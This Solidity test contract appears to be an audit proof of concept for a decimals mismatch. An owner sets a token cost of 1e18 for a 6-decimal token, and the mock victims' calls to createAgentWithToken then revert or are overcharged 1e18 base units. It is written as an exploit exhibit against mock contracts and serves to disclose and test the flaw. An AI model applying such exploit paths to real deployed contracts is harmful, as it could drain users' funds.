// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Token6_9113_L01_r1 is MockERC20 {
    function decimals() public pure returns (uint8) {
        return 6;
    }
}

contract Exploit_9113_L01_r1 is ExhibitHarness {
    Token6_9113_L01_r1 internal token6;
    address internal constant VICTIM = address(0xBEEF);
    address internal constant VICTIM2 = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        token6 = new Token6_9113_L01_r1();
        _measureToken(address(token6));
        _victim(VICTIM);
        _victim(VICTIM2);
        _attacker(address(this));

        blueprint.addPaymentAddress(address(token6));

        _beforeProbe();

        // Owner configures 1e18 (18-decimal whole-token convention) for a 6-decimal token
        blueprint.setCreateAgentTokenCost(address(token6), 1e18);

        _afterProbe();
        _overcharge();
    }

    function _beforeProbe() private {
        token6.mint(VICTIM, 100e6);
        vm.prank(VICTIM);
        token6.approve(address(blueprint), 10e6);
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            projectId,
            "proposal",
            address(0),
            "https://x",
            address(token6)
        );
        vm.prank(VICTIM);
        bool ok = _probe("createAgentWithToken", address(blueprint), data);
        assertTrue(ok, "before cost set should succeed");
    }

    function _afterProbe() private {
        token6.mint(VICTIM2, 100e6);
        vm.prank(VICTIM2);
        token6.approve(address(blueprint), 10e6);
        bytes32 pid = keccak256("project2");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid,
            "proposal2",
            address(0),
            "https://x",
            address(token6)
        );
        vm.prank(VICTIM2);
        bool ok = _probe("createAgentWithToken", address(blueprint), data);
        assertFalse(ok, "after cost set should revert with modest allowance");
    }

    function _overcharge() private {
        token6.mint(VICTIM2, 10e18);
        vm.prank(VICTIM2);
        token6.approve(address(blueprint), 10e18);
        uint256 beforeBal = token6.balanceOf(VICTIM2);
        bytes32 pid = keccak256("project3");
        vm.prank(VICTIM2);
        blueprint.createAgentWithToken(pid, "proposal3", address(0), "https://x", address(token6));
        uint256 afterBal = token6.balanceOf(VICTIM2);
        assertEq(beforeBal - afterBal, 1e18, "victim overcharged 1e18 base units");
    }
}
